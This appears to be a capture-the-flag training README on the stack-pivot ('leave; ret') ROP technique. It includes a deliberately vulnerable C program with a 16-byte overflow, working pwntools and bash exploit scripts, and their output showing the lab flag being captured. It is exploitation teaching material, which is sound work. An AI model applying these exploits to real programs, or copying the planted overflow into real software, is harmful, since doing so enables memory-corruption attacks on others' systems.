# Stack pivot (leave; ret)

> **Category:** PWN · ROP · **Difficulty:** Intermediate → Advanced · **Owner:** P3 · **Lab demo:** `solves/s16_stack_pivot.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [ROP chains (ret2syscall)](../rop-chains/README.md) · [ret2win (stack overflow to a win function)](../ret2win/README.md) · [Sigreturn-oriented programming (SROP)](../srop/README.md)
> **Practice first:** exercise P16 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** When the overflow only reaches saved rbp and the return address, move the stack (rsp) to memory you control and run a longer chain there.
- **Objective:** Place a chain in a known buffer, then pivot with `leave; ret` (or `pop rsp`, `xchg rsp`).
- **Concepts:** `leave` = `mov rsp, rbp; pop rbp`, fake frames, room for callee frames.
- **Typical difficulty:** Intermediate → Advanced.

## Recognition

- Overflow of exactly 16 bytes past the buffer.
- A second input into a global or heap buffer at a known address.
- Gadgets `leave; ret`, `pop rsp; ret`, `xchg rax, rsp`.

## Prerequisites

- After your overflow: function's own leave sets rbp = your value; returning into `leave; ret` sets rsp = that value + 8 and pops the chain.
- Functions called from the chain need stack space *below* the fake stack: pivot high into the buffer.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| ROPgadget / ropper | List gadgets | `ROPgadget --binary ./chall \| grep 'pop rdi'` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)
- Kali solutions build each payload with one `perl -e 'print pack("Q<", …)'` call: a payload split over several writes can be read in pieces by `read()`.

## Solving workflow

1. Find a writable buffer at a known address (no PIE: `.bss`).
2. Write `[fake rbp][chain…]` high inside it.
3. Overflow: saved rbp = buffer address, return = `leave; ret`.
4. Debug in gdb if the chain crashes in a callee (stack too close to the start of the buffer).

**If that fails:**
- PIE → leak first.
- Chain on the heap: leak the heap address, then pivot there.

## Worked example (verified in the local lab)

The program reads 4 KB into a global `profile`, then lets a 32-byte bio overflow by 16 bytes.

Challenge files (`public/16/`): `16_stack_pivot.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/16_stack_pivot.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/16_stack_pivot.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Stack pivot: the overflow reaches only saved rbp + return address (16 bytes), too little for a chain.
   But the program first stores a long 'profile' in a global buffer: build the chain there and move rsp to it
   with leave; ret. */
char profile[0x1000];
void win(void) { print_flag(); }
void vuln(void) {
    char buf[32];
    printf("Profile: ");
    read(0, profile, sizeof profile);
    printf("Short bio: ");
    read(0, buf, 32 + 16);                                                          /* BUG: 16 bytes too many */
}
int main(void) { setup(); vuln(); puts("bye"); return 0; }
```
<!-- END lab-source src/16_stack_pivot.c -->

<!-- BEGIN demo-code s16 -->
_File: `challenges/pwn/scripts/lab/solves/s16_stack_pivot.py`_

```python
"""16 Stack pivot: put a small ROP chain in the global profile buffer, then use the 16-byte overflow to
set saved rbp = fake stack and return into `leave; ret`, which moves rsp onto our chain."""
from common import start, step, show, done, find_flag, protections
from pwn import p64, ROP

elf, io = start("16")
show("protections", protections(elf))
rop = ROP(elf)
leave_ret = rop.find_gadget(["leave", "ret"])[0]
ret = rop.find_gadget(["ret"])[0]
fake = elf.symbols["profile"] + 0xf00          # leave room below for the stack frames of win/printf
show("profile (global)", hex(elf.symbols["profile"]))
show("leave; ret", hex(leave_ret))
step("profile at fake: [new rbp][ret][win]  (leave: rsp = rbp; pop rbp; then ret pops our chain)")
chain = p64(0) + p64(ret) + p64(elf.symbols["win"])
io.sendafter(b"Profile: ", (b"P" * 0xf00 + chain).ljust(0x1000, b"\x00"))
step("Bio overflow: 0x20 bytes + saved rbp = fake + return = leave; ret")
io.sendafter(b"bio: ", b"A" * 0x20 + p64(fake) + p64(leave_ret))
out = io.recvall(timeout=3)
show("output", out)
done(find_flag(out))
```
<!-- END demo-code s16 -->

Output of the verified run:

<!-- BEGIN demo-output s16 -->
```text
$ python3 solves/s16_stack_pivot.py
protections: arch=amd64 RELRO=Partial canary=False NX=True PIE=False
    profile (global): 0x404080
    leave; ret: 0x401366
[*] profile at fake: [new rbp][ret][win]  (leave: rsp = rbp; pop rbp; then ret pops our chain)
[*] Bio overflow: 0x20 bytes + saved rbp = fake + return = leave; ret
    output: b'FLAG{leave_ret_moves_the_stack}\n\n'
[+] FLAG: FLAG{leave_ret_moves_the_stack}
```
<!-- END demo-output s16 -->

**Why it works:** vuln's leave loads our fake rbp; the second leave (gadget) moves rsp there and `ret` starts the chain [ret, win].

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s16 -->
_File: `challenges/pwn/scripts/lab/solves/s16_stack_pivot.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 16 Stack pivot from a Kali terminal: chain [rbp][ret][win] at profile+0xf00, then the bio overflow sets
# saved rbp = profile+0xf00 and returns into 'leave; ret' (found with ROPgadget).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=16; cd ../public/$N
pk() { perl -e 'print join "", map { /^s:(.*)/s ? $1 : /^z:(\d+)/ ? "\0" x $1 : /^A:(\d+)/ ? "A" x $1 : pack("Q<", hex) } @ARGV' -- "$@"; }
# pk builds one payload in a single write(): hex = 8-byte little-endian word, s:TEXT, z:N zero bytes, A:N letters
profile=$(nm chall | awk '$3=="profile"{print $1}'); win=$(nm chall | awk '$3=="win"{print $1}')
lr=$(ROPgadget --binary chall --only "leave|ret" | awk '/: leave ; ret$/ && !f {print $1; f=1}')
ret=$(ROPgadget --binary chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
fake=$(printf %x $(( 0x$profile + 0xf00 )))
echo "[*] profile 0x$profile, fake stack 0x$fake, leave;ret $lr, win 0x$win"
{ pk A:3840 0 ${ret#0x} $win z:232; sleep 0.3; pk A:32 $fake ${lr#0x}; } | ./chall | tee /tmp/o$N; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s16 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s16 -->
```text
$ bash solves/s16_stack_pivot.sh
[*] profile 0x0000000000404080, fake stack 0x404f80, leave;ret 0x0000000000401366, win 0x0000000000401368
Profile: Short bio: FLAG{leave_ret_moves_the_stack}


[+] FLAG: FLAG{leave_ret_moves_the_stack}
```
<!-- END demo-kali-output s16 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Pivoting to the start of the buffer: printf's frame runs below it into other globals (e.g. stdout) and crashes.
- Forgetting that `leave` pops a fake rbp (first 8 bytes).

### Advanced techniques and variations

- Pivot + ret2libc + read() to load a second stage.
- `pop rsp` gadgets and `xchg` pivots in static binaries.

## Quick reference

| Clue / situation | First action |
|---|---|
| Overflow = rbp + ret only | Chain in a known buffer + leave; ret |
